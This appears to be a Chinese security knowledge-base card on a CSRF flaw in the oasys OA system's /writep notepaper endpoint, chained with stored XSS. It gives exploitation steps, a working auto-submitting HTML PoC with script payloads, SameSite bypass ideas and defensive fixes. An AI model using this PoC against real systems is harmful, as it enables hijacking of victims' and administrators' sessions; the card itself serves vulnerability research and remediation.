---
id: web-generic-csrf-oasys-writep-notepaper-no-token
title: oasys OA 保存便签 /writep 无 CSRF Token：跨站表单借受害者会话写便签，结合便签存储型 XSS 可打管理员
type: scenario
domain: web
path: web/generic/csrf
technique: oasys-writep-notepaper-no-token-csrf
aliases:
- oasys CSRF
- 保存便签 CSRF
- writep 无 token
- oa_system CSRF
tags:
- java
- springboot
- csrf
- oasys
- oa
- source-audit
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V787
  verified_at: '2026-11-14T22:32:48+08:00'
  notes: 已对照原文与全部图核对：savepaper 仅 @SessionAttribute(userId)、@RequestParam concent(required=false)、ndao.save 后 redirect /userpanel（图52）；POST /writep 无 token 字段、body notepaperId&title&concent、响应 302（图53）；Burp CSRF PoC 生成器隐藏字段 notepaperId/title/concent/submit（图47/49/54）；浏览器提交与用户面板便签弹框（图50/55）；admin 208 条便签（图48/51）。本次修正：删除『原文抓包写成 concet 也能工作』的错误说法，PoC 字段名 concet→concent。未验证点：跨站投递未实际复现（原文以 Burp PoC 生成+同浏览器提交演示）；SameSite 未实测；无版本号。dedup related 非同链，dup-scan 无 pair。
---

## 一句话结论

oasys OA 的保存便签接口 `POST /writep`（`savepaper`）只依赖会话 Cookie 鉴权，不校验 CSRF Token 也不校验 Origin/Referer，参数 `notepaperId/title/concent` 从表单直接读取；攻击者在自己站点放一个自动提交表单，诱使已登录用户访问即可以其身份写入便签——若写入内容为便签存储型 XSS payload，随后受害者（含管理员）浏览「我的便签」即触发脚本，形成 CSRF + 存储 XSS 组合链。

## 原理

- **接口鉴权模型**：`UserpanelController.savepaper(Notepaper npaper, @SessionAttribute("userId") Long userId, @RequestParam(value="concent", required=false) String concent)` 仅通过会话中的 `userId` 识别用户，随后 `ndao.save(npaper)` 落库；请求体为普通 `application/x-www-form-urlencoded`，浏览器跨站表单可直接构造。
- **无防护**：没有 token 字段校验、没有 `Origin/Referer` 校验、没有 `SameSite` 显式配置（Spring Boot 默认未设置），因此任意第三方页面都能向 `/writep` 发起携带会话的 POST。
- **CSRF 的价值**：单写便签看似无害，但便签列表是用户面板常驻页面（原文 admin 面板有 208 条），写入的 `title/concent` 又会原样渲染（见存储型 XSS 卡），等于把「一次性请求伪造」升级为「持久化脚本注入」，可进一步以受害者身份执行后台操作。
- **Burp CSRF PoC 生成**：原文用 Burp 对 `POST /writep` 生成自动提交 HTML，仅含隐藏字段 `notepaperId/title/concent/submit`，无需任何 token。

## 触发条件

- 受害者已登录 oasys 且访问攻击者页面（或存在投放点）。
- 目标未启用 CSRF Token/Origin 校验（原文实现如此）。
- 便签渲染存在存储型 XSS（同项目确实存在）。

## 利用步骤

1. 抓取正常保存便签请求：`POST /writep`，体为 `notepaperId=&title=111&concent=1`（参数名是 `concent`，代码中同名 `@RequestParam(value="concent", required=false)` 兜底）。
2. 用 Burp「CSRF PoC generator」或手写 HTML 构造自动提交表单，`action` 指向 `http://target/writep`，隐藏字段填 `title`/`concent` 为 XSS payload（如 `111"><script>alert(document.cookie)</script>`）。
3. 将页面托管后诱导受害者打开；浏览器带 JSESSIONID 自动 POST，后端 302 回 `/userpanel`。
4. 受害者（或浏览同一便签的管理员）打开便签列表即执行脚本；进一步可 fetch 后台管理接口完成提权/操作。

## PoC

```html
<html><body>
<form action="http://target/writep" method="POST">
  <input type="hidden" name="notepaperId" value="">
  <input type="hidden" name="title" value='111"><script>alert("XSS")</script>'>
  <input type="hidden" name="concent" value='1"><script>alert("XSS")</script>'>
  <input type="hidden" name="submit" value="Submit request">
</form>
<script>document.forms[0].submit();</script>
</body></html>
```

## 变体与关联

- 变体：同项目其他表单（保存日程、部门、用户、文件操作）同样无 Token，可批量构造；`SameSite=Lax` 下用顶级 GET 导航或 method override 绕过。
- 关联：[[web-generic-csrf-missing-token-state-changing-endpoint]]（无 Token 状态变更通法）；[[web-generic-xss-oasys-stored-multi-endpoint]]（便签存储型 XSS，本卡的持久化落地）；[[web-generic-csrf-samesite-lax-120s-cookie-refresh-post-window]]。
- 边界：需受害者会话且访问攻击者页面；若浏览器/网关已强制 SameSite=None 外的策略需相应调整投递方式。

## 检测与防御

- 所有状态变更接口引入 CSRF Token（与会话绑定）或校验 `Origin/Referer`；会话 Cookie 设 `SameSite=Lax/Strict`。
- 便签等写入接口对 `title/concent` 做输入净化，渲染做输出编码（与存储型 XSS 一并修复）。
- 敏感操作要求二次确认；记录审计日志。
